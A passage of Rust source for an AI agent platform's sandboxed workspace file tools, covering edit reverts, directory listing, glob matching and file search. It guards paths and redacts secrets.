            u32::try_from(a_mid.len()).unwrap_or(u32::MAX),
            u32::try_from(b_mid.len()).unwrap_or(u32::MAX),
        )
    }
}

/// Format a compact hunked unified-style diff preview from already-scrubbed `before_content` / `after_content`.
#[must_use]
pub fn format_compact_diff_preview(
    before: Option<&str>,
    after: Option<&str>,
    max_lines: usize,
) -> String {
    krewos_web::diff::format_unified_text(before, after, before.is_some(), max_lines)
}

/// Atomically revert a [`crate::permissions::WorkspaceEditJournalRow`] on disk after verifying `after_rev`.
/// Returns `Ok(Some(restored_rev))` when restoring a pre-existing file, or `Ok(None)` when unlinking a newly created file.
pub async fn revert_workspace_journal_entry_on_disk(
    config: &ShellExecConfig,
    agent_id: &str,
    entry: &crate::permissions::WorkspaceEditJournalRow,
    caller_expected_rev: Option<&str>,
    secret_paths: &BTreeSet<String>,
) -> Result<Option<String>, WorkspaceRevertError> {
    if entry.reverted_at_ms.is_some() {
        return Err(WorkspaceRevertError::AlreadyReverted);
    }
    if !entry.reversible {
        return Err(WorkspaceRevertError::NotReversible);
    }
    let Some(workdir) = AgentWorkdir::parse(agent_id.trim()) else {
        return Err(WorkspaceRevertError::InvalidAgent);
    };
    let rel = WorkspaceRelPath::parse(&entry.path)
        .map_err(|e| WorkspaceRevertError::InvalidPath(e.to_string()))?;
    if rel.is_root() {
        return Err(WorkspaceRevertError::InvalidPath(
            "cannot revert workspace root".into(),
        ));
    }
    if secret_paths.contains(rel.as_str())
        || is_protected_git_path(rel.as_str())
        || is_protected_cargo_config_path(rel.as_str())
        || is_protected_shell_startup_path(rel.as_str())
    {
        return Err(WorkspaceRevertError::InvalidPath(
            "cannot revert a protected secret, git, cargo config, or shell startup path".into(),
        ));
    }
    let agent_root = verify_workspace_and_agent_root(config.workspace_root(), &workdir).map_err(
        |e| match e {
            WorkspaceOpError::InvalidPath(msg) => WorkspaceRevertError::InvalidPath(msg),
            other => WorkspaceRevertError::Io(other.to_string()),
        },
    )?;

    let current = match read_workspace_file_bounded(
        config.identity(),
        agent_root.clone(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        false,
    )
    .await
    {
        Ok(r) => r,
        Err(WorkspaceOpError::NotFound(_)) => {
            return Err(WorkspaceRevertError::ConflictRevMismatch {
                expected_rev: entry.after_rev.clone(),
                actual_rev: None,
            });
        }
        Err(WorkspaceOpError::InvalidPath(msg) | WorkspaceOpError::IsADirectory(msg)) => {
            return Err(WorkspaceRevertError::InvalidPath(msg));
        }
        Err(err) => return Err(WorkspaceRevertError::Io(err.to_string())),
    };

    if current.total_size > WORKSPACE_TEXT_MAX_BYTES as u64 {
        return Err(WorkspaceRevertError::ConflictRevMismatch {
            expected_rev: entry.after_rev.clone(),
            actual_rev: Some("oversized".into()),
        });
    }
    let actual_rev = compute_file_rev(&current.bytes);
    if actual_rev != entry.after_rev
        || caller_expected_rev.is_some_and(|exp| !exp.trim().is_empty() && exp.trim() != actual_rev)
    {
        return Err(WorkspaceRevertError::ConflictRevMismatch {
            expected_rev: entry.after_rev.clone(),
            actual_rev: Some(actual_rev),
        });
    }

    let file_abs = rel.resolve_under(&agent_root);
    if entry.existed_before {
        let Some(ref before_text) = entry.before_content else {
            return Err(WorkspaceRevertError::NotReversible);
        };
        let bytes = before_text.as_bytes().to_vec();
        write_workspace_file_atomic(
            config.workspace_identity(),
            agent_root,
            rel,
            bytes.clone(),
            true,
        )
        .await
        .map_err(|e| match e {
            WorkspaceOpError::InvalidPath(msg) | WorkspaceOpError::IsADirectory(msg) => {
                WorkspaceRevertError::InvalidPath(msg)
            }
            other => WorkspaceRevertError::Io(other.to_string()),
        })?;
        if config.lsp_enabled() {
            config
                .lsp_manager()
                .sync_reverted_file(workdir.as_str(), &file_abs, Some(before_text))
                .await;
        }
        Ok(Some(compute_file_rev(&bytes)))
    } else {
        unlink_workspace_created_file_atomic(config.workspace_identity(), agent_root, rel)
            .await
            .map_err(|e| match e {
                WorkspaceOpError::InvalidPath(msg) | WorkspaceOpError::IsADirectory(msg) => {
                    WorkspaceRevertError::InvalidPath(msg)
                }
                other => WorkspaceRevertError::Io(other.to_string()),
            })?;
        if config.lsp_enabled() {
            config
                .lsp_manager()
                .sync_reverted_file(workdir.as_str(), &file_abs, None)
                .await;
        }
        Ok(None)
    }
}

/// Execute one of the built-in workspace file tools (`list_files`, `search_files`, `read_file`,
/// `write_file`, `edit_file`, `lsp`) inside `<workspace_root>/<acting_agent_id>`.
pub async fn execute_workspace_tool(
    tool_name: &str,
    config: &ShellExecConfig,
    acting_agent_id: &str,
    arguments: &Value,
    vault_secrets: &[ResolvedVaultSecret],
    redactor: &VaultRedactor,
) -> (bool, Value) {
    let (ok, val, _) = execute_workspace_tool_with_mutations(
        tool_name,
        config,
        acting_agent_id,
        arguments,
        vault_secrets,
        redactor,
    )
    .await;
    (ok, val)
}

/// Execute a workspace tool and also return any committed disk mutations for `workspace_edit_journal`.
pub async fn execute_workspace_tool_with_mutations(
    tool_name: &str,
    config: &ShellExecConfig,
    acting_agent_id: &str,
    arguments: &Value,
    vault_secrets: &[ResolvedVaultSecret],
    redactor: &VaultRedactor,
) -> (bool, Value, Vec<CapturedWorkspaceMutation>) {
    let Some(workdir) = AgentWorkdir::parse(acting_agent_id.trim()) else {
        let (ok, val) = tool_err("invalid_agent", "invalid acting agent id");
        return (ok, val, Vec::new());
    };
    let agent_root = match verify_workspace_and_agent_root(config.workspace_root(), &workdir) {
        Ok(root) => root,
        Err(err) => {
            let (ok, val) = workspace_op_err_to_tool_result(err);
            return (ok, val, Vec::new());
        }
    };
    let ws_identity = config.workspace_identity();
    if matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) {
        let root_for_provision = agent_root.clone();
        match tokio::task::spawn_blocking(move || {
            crate::shell_exec::ensure_workspace_target_dir_sync(&root_for_provision, ws_identity)
        })
        .await
        {
            Ok(Ok(())) => {}
            Ok(Err(err)) => {
                let (ok, val) =
                    workspace_op_err_to_tool_result(WorkspaceOpError::Io(err.to_string()));
                return (ok, val, Vec::new());
            }
            Err(join_err) => {
                let (ok, val) = tool_err("workspace_io", join_err.to_string());
                return (ok, val, Vec::new());
            }
        }
    }
    let secret_paths = secret_paths_from_resolved_secrets(vault_secrets);
    let mut mutations = Vec::new();

    let (ok, raw_value) = match tool_name {
        LIST_FILES_TOOL_NAME => exec_list_files(config, &workdir, &agent_root, arguments).await,
        SEARCH_FILES_TOOL_NAME => {
            exec_search_files(
                config,
                &workdir,
                &agent_root,
                arguments,
                &secret_paths,
                redactor,
            )
            .await
        }
        READ_FILE_TOOL_NAME => {
            exec_read_file(
                config,
                &workdir,
                &agent_root,
                arguments,
                &secret_paths,
                redactor,
            )
            .await
        }
        WRITE_FILE_TOOL_NAME => {
            exec_write_file(
                config,
                &workdir,
                &agent_root,
                arguments,
                vault_secrets,
                &secret_paths,
                &mut mutations,
            )
            .await
        }
        EDIT_FILE_TOOL_NAME => {
            exec_edit_file(
                config,
                &workdir,
                &agent_root,
                arguments,
                vault_secrets,
                &secret_paths,
                redactor,
                &mut mutations,
            )
            .await
        }
        LSP_TOOL_NAME => exec_lsp(config, &workdir, &agent_root, arguments, &secret_paths).await,
        _ => tool_err(
            "unknown_workspace_tool",
            format!("unsupported tool '{tool_name}'"),
        ),
    };

    // Final defense-in-depth scrub across all JSON string fields.
    let scrubbed = if redactor.is_empty() {
        raw_value
    } else {
        redactor.redact_json_value(&raw_value)
    };
    (ok, scrubbed, mutations)
}

fn should_skip_noisy_dirs(rel: &WorkspaceRelPath) -> bool {
    !rel.segments()
        .iter()
        .any(|seg| NOISY_DEPENDENCY_DIRS.contains(&seg.as_str()))
}

fn is_ignored_recursive_dir(name: &str, skip_noisy: bool) -> bool {
    name == ".git" || (skip_noisy && NOISY_DEPENDENCY_DIRS.contains(&name))
}

enum WalkAttemptError {
    PermissionDenied,
    Op(WorkspaceOpError),
}

fn verify_dir_chain_checked(
    agent_root: &Path,
    segments: &[String],
) -> Result<(), WalkAttemptError> {
    let mut cur = agent_root.to_path_buf();
    for seg in segments {
        cur.push(seg);
        let meta = fs::symlink_metadata(&cur).map_err(|err| match err.kind() {
            std::io::ErrorKind::NotFound => WalkAttemptError::Op(WorkspaceOpError::NotFound(
                format!("directory not found: {seg}"),
            )),
            std::io::ErrorKind::PermissionDenied => WalkAttemptError::PermissionDenied,
            _ => WalkAttemptError::Op(WorkspaceOpError::Io(err.to_string())),
        })?;
        if meta.file_type().is_symlink() {
            return Err(WalkAttemptError::Op(WorkspaceOpError::InvalidPath(
                "symbolic links cannot be traversed in workspace paths".to_string(),
            )));
        }
        if !meta.file_type().is_dir() {
            return Err(WalkAttemptError::Op(WorkspaceOpError::InvalidPath(
                format!("path component '{seg}' is not a directory"),
            )));
        }
    }
    Ok(())
}

async fn exec_list_files(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
) -> (bool, Value) {
    let raw_path = arguments.get("path").and_then(Value::as_str).unwrap_or("");
    let rel = match normalize_agent_workspace_path(
        raw_path,
        config.workspace_root(),
        workdir.as_str(),
        true,
    ) {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };
    let recursive = arguments
        .get("recursive")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let max_depth = match parse_optional_usize_zero_as_none(arguments, "max_depth") {
        Ok(Some(d)) => d.min(LIST_FILES_MAX_RECURSIVE_DEPTH),
        Ok(None) => {
            if recursive {
                LIST_FILES_DEFAULT_RECURSIVE_DEPTH
            } else {
                1
            }
        }
        Err(msg) => return tool_err("invalid_arguments", msg),
    };
    let effective_depth = if recursive { max_depth } else { 1 };
    let include_hidden = arguments
        .get("include_hidden")
        .and_then(Value::as_bool)
        .unwrap_or(true);
    let skip_noisy = should_skip_noisy_dirs(&rel);
    let max_walk_depth =
        effective_depth.min(WORKSPACE_MAX_DEPTH.saturating_sub(rel.segments().len()));

    let ws_identity = config.workspace_identity();
    if matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) {
        // Ensure `agent_root` exists as `2770` without recursively walking or chmodding subdirectories.
        let root_for_provision = agent_root.to_path_buf();
        let provision_res = tokio::task::spawn_blocking(move || {
            crate::shell_exec::ensure_workspace_target_dir_sync(&root_for_provision, ws_identity)
        })
        .await;
        match provision_res {
            Ok(Ok(())) => {}
            Ok(Err(err)) => {
                return workspace_op_err_to_tool_result(WorkspaceOpError::Io(err.to_string()));
            }
            Err(err) => {
                return workspace_op_err_to_tool_result(WorkspaceOpError::Io(err.to_string()));
            }
        }
    }

    let agent_root_owned = agent_root.to_path_buf();
    let rel_owned = rel.clone();
    let fail_on_perm_denied = matches!(ws_identity, SandboxIdentity::SwitchTo { .. });
    let res = tokio::task::spawn_blocking(
        move || -> Result<(Vec<ToolListEntry>, bool), WalkAttemptError> {
            if matches!(ws_identity, SandboxIdentity::Inherit) {
                fs::create_dir_all(&agent_root_owned)
                    .map_err(|e| WalkAttemptError::Op(WorkspaceOpError::Io(e.to_string())))?;
            }
            verify_dir_chain_checked(&agent_root_owned, rel_owned.segments())?;
            let root_dir = rel_owned.resolve_under(&agent_root_owned);
            let meta = fs::symlink_metadata(&root_dir).map_err(|err| match err.kind() {
                std::io::ErrorKind::NotFound => WalkAttemptError::Op(WorkspaceOpError::NotFound(
                    "directory not found".to_string(),
                )),
                std::io::ErrorKind::PermissionDenied => WalkAttemptError::PermissionDenied,
                _ => WalkAttemptError::Op(WorkspaceOpError::Io(err.to_string())),
            })?;
            if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
                return Err(WalkAttemptError::Op(WorkspaceOpError::InvalidPath(
                    "target path is not a directory".to_string(),
                )));
            }

            let mut entries = Vec::new();
            let mut truncated = false;
            collect_list_entries_recursive(
                &root_dir,
                rel_owned.as_str(),
                1,
                max_walk_depth,
                include_hidden,
                skip_noisy,
                fail_on_perm_denied,
                &mut entries,
                &mut truncated,
            )?;
            Ok((entries, truncated))
        },
    )
    .await;

    let final_res: Result<(Vec<ToolListEntry>, bool), WorkspaceOpError> = match res {
        Ok(Ok(pair)) => Ok(pair),
        #[cfg(unix)]
        Ok(Err(WalkAttemptError::PermissionDenied)) => {
            if let SandboxIdentity::SwitchTo { uid, .. } = config.identity() {
                collect_list_entries_via_sandbox(
                    agent_root,
                    &rel,
                    max_walk_depth,
                    include_hidden,
                    skip_noisy,
                    Some(uid),
                )
                .await
            } else {
                Err(WorkspaceOpError::Io("permission denied".to_string()))
            }
        }
        #[cfg(not(unix))]
        Ok(Err(WalkAttemptError::PermissionDenied)) => {
            Err(WorkspaceOpError::Io("permission denied".to_string()))
        }
        Ok(Err(WalkAttemptError::Op(err))) => Err(err),
        Err(join_err) => return tool_err("workspace_io", join_err.to_string()),
    };

    match final_res {
        Ok((entries, truncated)) => (
            true,
            json!({
                "ok": true,
                "path": rel.as_str(),
                "entries": entries,
                "truncated": truncated,
            }),
        ),
        Err(err) => workspace_op_err_to_tool_result(err),
    }
}

#[allow(clippy::too_many_arguments)]
fn collect_list_entries_recursive(
    dir_fs_path: &Path,
    dir_rel_path: &str,
    current_depth: usize,
    max_depth: usize,
    include_hidden: bool,
    skip_noisy: bool,
    fail_on_perm_denied: bool,
    out: &mut Vec<ToolListEntry>,
    truncated: &mut bool,
) -> Result<(), WalkAttemptError> {
    if current_depth > max_depth {
        return Ok(());
    }
    let read_dir = fs::read_dir(dir_fs_path).map_err(|err| match err.kind() {
        std::io::ErrorKind::NotFound => WalkAttemptError::Op(WorkspaceOpError::NotFound(
            "directory not found".to_string(),
        )),
        std::io::ErrorKind::PermissionDenied => WalkAttemptError::PermissionDenied,
        _ => WalkAttemptError::Op(WorkspaceOpError::Io(err.to_string())),
    })?;

    let mut level_items: Vec<(bool, String, PathBuf, ToolListEntry)> = Vec::new();
    for item in read_dir.flatten() {
        let file_name = item.file_name();
        let Some(name_str) = file_name.to_str() else {
            continue;
        };
        if name_str.is_empty()
            || name_str == "."
            || name_str == ".."
            || is_internal_temp_name(name_str)
            || name_str
                .chars()
                .any(|c| c == '/' || c == '\\' || c.is_control())
        {
            continue;
        }
        if !include_hidden && name_str.starts_with('.') {
            continue;
        }
        let entry_fs = item.path();
        let Ok(meta) = fs::symlink_metadata(&entry_fs) else {
            continue;
        };
        let ft = meta.file_type();
        let (kind, is_dir, size) = if ft.is_symlink() {
            ("symlink", false, 0)
        } else if ft.is_dir() {
            ("dir", true, 0)
        } else if ft.is_file() {
            ("file", false, meta.len())
        } else {
            continue;
        };
        let rel_path = if dir_rel_path.is_empty() {
            name_str.to_string()
        } else {
            format!("{dir_rel_path}/{name_str}")
        };
        let modified_at = modified_unix_seconds_str(&meta);
        level_items.push((
            is_dir,
            name_str.to_string(),
            entry_fs,
            ToolListEntry {
                path: rel_path,
                kind,
                size,
                modified_at,
            },
        ));
    }

    // Directories first, then case-insensitive alphabetical order.
    level_items.sort_by(|a, b| {
        b.0.cmp(&a.0)
            .then_with(|| a.1.to_ascii_lowercase().cmp(&b.1.to_ascii_lowercase()))
            .then_with(|| a.1.cmp(&b.1))
    });

    for (is_dir, name, entry_fs, entry_json) in level_items {
        if out.len() >= LIST_FILES_MAX_ENTRIES {
            *truncated = true;
            return Ok(());
        }
        let sub_rel = entry_json.path.clone();
        out.push(entry_json);
        if is_dir && current_depth < max_depth && !is_ignored_recursive_dir(&name, skip_noisy) {
            match collect_list_entries_recursive(
                &entry_fs,
                &sub_rel,
                current_depth + 1,
                max_depth,
                include_hidden,
                skip_noisy,
                fail_on_perm_denied,
                out,
                truncated,
            ) {
                Ok(()) => {}
                Err(WalkAttemptError::PermissionDenied) if fail_on_perm_denied => {
                    return Err(WalkAttemptError::PermissionDenied);
                }
                Err(_) => {}
            }
            if *truncated {
                return Ok(());
            }
        }
    }
    Ok(())
}

#[derive(Clone)]
enum SearchMatcher {
    Literal {
        needle: String,
        case_sensitive: bool,
    },
    Regex(regex::Regex),
}

impl SearchMatcher {
    fn build(query: &str, case_sensitive: bool, use_regex: bool) -> Result<Self, String> {
        if use_regex {
            let re = regex::RegexBuilder::new(query)
                .case_insensitive(!case_sensitive)
                .size_limit(SEARCH_REGEX_SIZE_LIMIT)
                .dfa_size_limit(SEARCH_REGEX_SIZE_LIMIT)
                .build()
                .map_err(|err| format!("invalid regex: {err}"))?;
            Ok(Self::Regex(re))
        } else {
            let needle = if case_sensitive {
                query.to_string()
            } else {
                query.to_lowercase()
            };
            Ok(Self::Literal {
                needle,
                case_sensitive,
            })
        }
    }

    fn is_match(&self, line: &str) -> bool {
        match self {
            Self::Literal {
                needle,
                case_sensitive,
            } => {
                if *case_sensitive {
                    line.contains(needle.as_str())
                } else {
                    line.to_lowercase().contains(needle.as_str())
                }
            }
            Self::Regex(re) => re.is_match(line),
        }
    }
}

#[derive(Clone)]
struct CompiledGlob {
    re: regex::Regex,
    match_basename: bool,
    opts_into_noisy_dir: bool,
}

impl CompiledGlob {
    fn parse(raw: &str, workspace_root: &Path, agent_id: &str) -> Result<Option<Self>, String> {
        if raw.is_empty() {
            return Ok(None);
        }
        if raw.len() > SEARCH_GLOB_MAX_BYTES {
            return Err(format!("glob exceeds {SEARCH_GLOB_MAX_BYTES} byte limit"));
        }
        if raw.chars().any(char::is_control) {
            return Err("glob must not contain control characters".to_string());
        }

        let mut pat = raw.trim();
        if pat.is_empty() {
            return Ok(None);
        }

        let ws_root_clean = workspace_root
            .to_string_lossy()
            .replace('\\', "/")
            .trim_end_matches('/')
            .to_string();
        let actual_agent_prefix = format!("{ws_root_clean}/{agent_id}");
        let default_agent_prefix = format!("{SHELL_EXEC_WORKSPACE_DEFAULT}/{agent_id}");

        let mut anchored_to_root = false;
        for prefix in [&actual_agent_prefix, &default_agent_prefix] {
            if let Some(rest) = pat.strip_prefix(prefix.as_str())
                && let Some(after_slash) = rest.strip_prefix('/')
            {
                pat = after_slash;
                anchored_to_root = true;
                break;
            }
        }
        if let Some(after_tilde) = pat.strip_prefix("~/") {
            pat = after_tilde;
            anchored_to_root = true;
        }
        while let Some(after_dot) = pat.strip_prefix("./") {
            pat = after_dot;
            anchored_to_root = true;
        }
        if let Some(after_slash) = pat.strip_prefix('/') {
            pat = after_slash;
            anchored_to_root = true;
        }
        if pat.is_empty() {
            return Err("invalid glob pattern: empty pattern after path prefix".to_string());
        }
        if pat.split(['/', '{', '}', ',']).any(|seg| seg == "..") {
            return Err("glob must not contain '..' path traversal segments".to_string());
        }

        let match_basename = !anchored_to_root && !pat.contains('/');
        let opts_into_noisy_dir = glob_targets_noisy_dir(pat, match_basename);
        let regex_source = glob_to_regex_source(pat)?;
        let re = regex::RegexBuilder::new(&regex_source)
            .size_limit(SEARCH_REGEX_SIZE_LIMIT)
            .dfa_size_limit(SEARCH_REGEX_SIZE_LIMIT)
            .build()
            .map_err(|err| format!("invalid glob pattern: {err}"))?;

        Ok(Some(Self {
            re,
            match_basename,
            opts_into_noisy_dir,
        }))
    }

    fn is_match(&self, rel_path: &str) -> bool {
        if self.match_basename {
            let basename = rel_path.rsplit('/').next().unwrap_or(rel_path);
            self.re.is_match(basename)
        } else {
            self.re.is_match(rel_path)
        }
    }
}

fn glob_targets_noisy_dir(pat: &str, match_basename: bool) -> bool {
    if match_basename {
        return false;
    }
    let first_seg = pat.split('/').next().unwrap_or("");
    if NOISY_DEPENDENCY_DIRS.contains(&first_seg) {
        return true;
    }
    if let Some(inner) = first_seg
        .strip_prefix('{')
        .and_then(|s| s.strip_suffix('}'))
    {
        return inner
            .split(',')
            .any(|alt| NOISY_DEPENDENCY_DIRS.contains(&alt));
    }
    false
}

fn push_regex_literal_char(out: &mut String, ch: char) {
    if matches!(
        ch,
        '\\' | '.' | '+' | '*' | '?' | '(' | ')' | '|' | '[' | ']' | '{' | '}' | '^' | '$'
    ) {
        out.push('\\');
    }
    out.push(ch);
}

fn glob_to_regex_source(pat: &str) -> Result<String, String> {
    let chars: Vec<char> = pat.chars().collect();
    let len = chars.len();
    let mut i = 0;
    let mut brace_depth: usize = 0;
    let mut out = String::with_capacity(len * 2 + 4);
    out.push('^');

    while i < len {
        let ch = chars[i];
        match ch {
            '\\' => {
                if i + 1 >= len {
                    return Err("invalid glob pattern: trailing backslash".to_string());
                }
                push_regex_literal_char(&mut out, chars[i + 1]);
                i += 2;
            }
            '*' => {
                if i + 1 < len && chars[i + 1] == '*' {
                    let star_start = i;
                    while i < len && chars[i] == '*' {
                        i += 1;
                    }
                    let at_seg_start =
                        star_start == 0 || matches!(chars[star_start - 1], '/' | '{' | ',');
                    if at_seg_start && i < len && chars[i] == '/' {
                        out.push_str("(?:[^/]+/)*");
                        i += 1;
                    } else if i == len || (brace_depth > 0 && matches!(chars[i], '}' | ',')) {
                        if star_start > 0 && chars[star_start - 1] == '/' {
                            out.push_str(".+");
                        } else {
                            out.push_str(".*");
                        }
                    } else {
                        out.push_str(".*");
                    }
                } else {
                    out.push_str("[^/]*");
                    i += 1;
                }
            }
            '?' => {
                out.push_str("[^/]");
                i += 1;
            }
            '[' => {
                i += 1;
                if i >= len {
                    return Err("invalid glob pattern: unclosed '['".to_string());
                }
                let negated = if matches!(chars[i], '!' | '^') {
                    i += 1;
                    true
                } else {
                    false
                };
                if i >= len {
                    return Err("invalid glob pattern: unclosed '['".to_string());
                }
                let mut body = String::new();
                let mut closed = false;
                let mut first_in_class = true;
                while i < len {
                    let cc = chars[i];
                    if cc == ']' && !first_in_class {
                        closed = true;
                        i += 1;
                        break;
                    }
                    let is_first = first_in_class;
                    first_in_class = false;
                    if cc == '\\' {
                        if i + 1 >= len {
                            return Err("invalid glob pattern: unclosed '['".to_string());
                        }
                        i += 1;
                        push_regex_literal_char(&mut body, chars[i]);
                        i += 1;
                        continue;
                    }
                    if cc == '/' {
                        return Err(
                            "invalid glob pattern: character class '[...]' cannot contain '/'"
                                .to_string(),
                        );
                    }
                    let next_is_close = i + 1 < len && chars[i + 1] == ']';
                    let next_is_dash = i + 1 < len && chars[i + 1] == '-';
                    if matches!(cc, '[' | ']' | '&' | '~')
                        || (cc == '-' && (is_first || next_is_close || next_is_dash))
                    {
                        body.push('\\');
                    }
                    body.push(cc);
                    i += 1;
                }
                if !closed || body.is_empty() {
                    return Err("invalid glob pattern: unclosed or empty '['".to_string());
                }
                if negated {
                    out.push_str("[^/");
                    out.push_str(&body);
                    out.push(']');
                } else {
                    out.push('[');
                    out.push_str(&body);
                    out.push_str("&&[^/]]");
                }
            }
            '{' => {
                if brace_depth >= 4 {
                    return Err(
                        "invalid glob pattern: brace nesting exceeds maximum depth of 4"
                            .to_string(),
                    );
                }
                brace_depth += 1;
                out.push_str("(?:");
                i += 1;
            }
            '}' => {
                if brace_depth == 0 {
                    return Err("invalid glob pattern: unmatched '}'".to_string());
                }
                brace_depth -= 1;
                out.push(')');
                i += 1;
            }
            ',' if brace_depth > 0 => {
                out.push('|');
                i += 1;
            }
            other => {
                push_regex_literal_char(&mut out, other);
                i += 1;
            }
        }
    }

    if brace_depth != 0 {
        return Err("invalid glob pattern: unclosed '{'".to_string());
    }
    out.push('$');
    Ok(out)
}

async fn exec_search_files(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    secret_paths: &BTreeSet<String>,
    redactor: &VaultRedactor,
) -> (bool, Value) {
    let Some(query) = arguments
        .get("query")
        .and_then(Value::as_str)
        .filter(|q| !q.is_empty())
    else {
        return tool_err("invalid_arguments", "query must be a non-empty string");
    };
    if query.len() > SEARCH_QUERY_MAX_BYTES {
        return tool_err(
            "invalid_arguments",
            format!("query exceeds {SEARCH_QUERY_MAX_BYTES} byte limit"),
        );
    }
    let raw_path = arguments.get("path").and_then(Value::as_str).unwrap_or("");
    let rel = match normalize_agent_workspace_path(
        raw_path,
        config.workspace_root(),
        workdir.as_str(),
        true,
    ) {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };
    let glob_filter = match arguments.get("glob") {
        None | Some(Value::Null) => None,
        Some(Value::String(raw_glob)) => {
            match CompiledGlob::parse(raw_glob, config.workspace_root(), workdir.as_str()) {
                Ok(compiled) => compiled,
                Err(msg) => return tool_err("invalid_arguments", msg),
            }
        }
        Some(_) => return tool_err("invalid_arguments", "glob must be a string"),
    };
    let use_regex = match arguments.get("regex") {
        None | Some(Value::Null) => false,
        Some(Value::Bool(b)) => *b,
        Some(_) => return tool_err("invalid_arguments", "regex must be a boolean"),
    };
    let case_sensitive = arguments
        .get("case_sensitive")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let matcher = match SearchMatcher::build(query, case_sensitive, use_regex) {
        Ok(m) => m,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };
    let max_results = match parse_optional_usize_zero_as_none(arguments, "max_results") {
        Ok(Some(n)) => n.min(SEARCH_FILES_HARD_MAX_RESULTS),
        Ok(None) => SEARCH_FILES_DEFAULT_MAX_RESULTS,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };

    let ws_identity = config.workspace_identity();
    let target_fs = rel.resolve_under(agent_root);
    if matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) {
        // Ensure `agent_root` exists as `2770` so `0700` agent directories (e.g. `.ssh`) retain strict permissions.
        let root_for_provision = agent_root.to_path_buf();
        let _ = tokio::task::spawn_blocking(move || {
            crate::shell_exec::ensure_workspace_target_dir_sync(&root_for_provision, ws_identity)
        })
        .await;
    }

    // Check whether `rel` points to a single file rather than a directory.
    if !rel.is_root() {
        if secret_paths.contains(rel.as_str()) {
            return tool_err(
                "secret_file_protected",
                "Vault materialized secret files cannot be searched directly",
            );
        }
        match fs::symlink_metadata(&target_fs) {
            Ok(meta) => {
                if meta.file_type().is_symlink() {
                    return tool_err(
                        "invalid_path",
                        "symbolic links cannot be traversed in workspace paths",
                    );
                }
                if meta.file_type().is_file() {
                    if let Some(ref gf) = glob_filter
                        && !gf.is_match(rel.as_str())
                    {
                        return (
                            true,
                            json!({
                                "ok": true,
                                "query": query,
                                "path": rel.as_str(),
                                "matches": [],
                                "truncated": false,
                            }),
                        );
                    }
                    return match read_workspace_file_bounded(
                        config.identity(),
                        agent_root.to_path_buf(),
                        rel.clone(),
                        WORKSPACE_TEXT_MAX_BYTES,
                        true,
                    )
                    .await
                    {
                        Ok(read_res) => {
                            let mut matches = Vec::new();
                            let mut truncated = false;
                            search_in_file_bytes(
                                rel.as_str(),
                                &read_res.bytes,
                                &matcher,
                                max_results,
                                redactor,
                                &mut matches,
                                &mut truncated,
                            );
                            (
                                true,
                                json!({
                                    "ok": true,
                                    "query": query,
                                    "path": rel.as_str(),
                                    "matches": matches,
                                    "truncated": truncated,
                                }),
                            )
                        }
                        Err(err) => workspace_op_err_to_tool_result(err),
                    };
                }
            }
            Err(err)
                if err.kind() == std::io::ErrorKind::PermissionDenied
                    && matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) =>
            {
                // Target sits inside a `0700` directory; probe as `<agent_uid>` for a regular file.
                // `InvalidPath` means either a directory (handled by the fallback walk below) or a
                // symlink (which the fallback walk also rejects with `InvalidPath`).
                match read_workspace_file_bounded(
                    config.identity(),
                    agent_root.to_path_buf(),
                    rel.clone(),
                    WORKSPACE_TEXT_MAX_BYTES,
                    true,
                )
                .await
                {
                    Ok(read_res) => {
                        let mut matches = Vec::new();
                        let mut truncated = false;
                        let glob_allows = glob_filter
                            .as_ref()
                            .is_none_or(|gf| gf.is_match(rel.as_str()));
                        if glob_allows {
                            search_in_file_bytes(
                                rel.as_str(),
                                &read_res.bytes,
                                &matcher,
                                max_results,
                                redactor,
                                &mut matches,
                                &mut truncated,
                            );
                        }
                        return (
                            true,
                            json!({
                                "ok": true,
                                "query": query,
                                "path": rel.as_str(),
                                "matches": matches,
                                "truncated": truncated,
                            }),
                        );
                    }
                    Err(WorkspaceOpError::InvalidPath(_)) => {}
                    Err(other_err) => return workspace_op_err_to_tool_result(other_err),
                }
            }
            Err(_) => {}
        }
    }

    let skip_noisy = should_skip_noisy_dirs(&rel)
        && !glob_filter
            .as_ref()
            .is_some_and(|gf| gf.opts_into_noisy_dir);
    let fail_on_perm_denied = matches!(ws_identity, SandboxIdentity::SwitchTo { .. });
    let agent_root_owned = agent_root.to_path_buf();
    let rel_owned = rel.clone();
    let secret_paths_owned = secret_paths.clone();
    let redactor_owned = redactor.clone();
    let matcher_owned = matcher.clone();
    let glob_owned = glob_filter.clone();

    let candidate_res = if matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) {
        Ok(Err(WalkAttemptError::PermissionDenied))
    } else {
        tokio::task::spawn_blocking(
            move || -> Result<(Vec<ToolSearchMatch>, Vec<WorkspaceRelPath>, bool), WalkAttemptError> {
                if matches!(ws_identity, SandboxIdentity::Inherit) {
                fs::create_dir_all(&agent_root_owned)
                    .map_err(|e| WalkAttemptError::Op(WorkspaceOpError::Io(e.to_string())))?;
            }
            verify_dir_chain_checked(&agent_root_owned, rel_owned.segments())?;
            let start_dir = rel_owned.resolve_under(&agent_root_owned);
            let meta = fs::symlink_metadata(&start_dir).map_err(|err| match err.kind() {
                std::io::ErrorKind::NotFound => {
                    WalkAttemptError::Op(WorkspaceOpError::NotFound("path not found".to_string()))
                }
                std::io::ErrorKind::PermissionDenied => WalkAttemptError::PermissionDenied,
                _ => WalkAttemptError::Op(WorkspaceOpError::Io(err.to_string())),
            })?;
            if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
                return Err(WalkAttemptError::Op(WorkspaceOpError::InvalidPath(
                    "target is neither a regular file nor a directory".to_string(),
                )));
            }

            let mut file_rels = Vec::new();
            let mut visited_entries = 0usize;
            let mut scan_limit_hit = false;
            let start_depth = rel_owned.segments().len();
            collect_searchable_files_recursive(
                &start_dir,
                rel_owned.as_str(),
                start_depth,
